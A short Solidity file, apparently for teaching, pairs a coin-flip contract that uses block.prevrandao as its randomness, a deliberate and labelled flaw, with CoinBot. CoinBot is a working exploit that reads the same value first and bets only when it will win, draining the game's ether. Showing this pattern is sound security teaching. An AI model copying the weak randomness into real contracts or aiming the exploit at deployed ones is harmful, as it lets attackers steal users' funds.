// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

/// A coin flip that trusts a block value. Do not copy this.
contract Coin {
    constructor() payable {}

    function flip() external payable {
        require(msg.value == 1 ether);
        // [flip]
        if (block.prevrandao % 2 == 0)
            _pay(msg.sender);
        // [end]
    }

    function _pay(address winner) internal {
        (bool ok,) = winner.call{value: 2 ether}("");
        require(ok);
    }
}

/// Reads the same value first, and only bets when it will win.
contract CoinBot {
    // [bot]
    function play(Coin coin) external {
        if (block.prevrandao % 2 != 0)
            return;
        coin.flip{value: 1 ether}();
    }
    // [end]

    receive() external payable {}
}
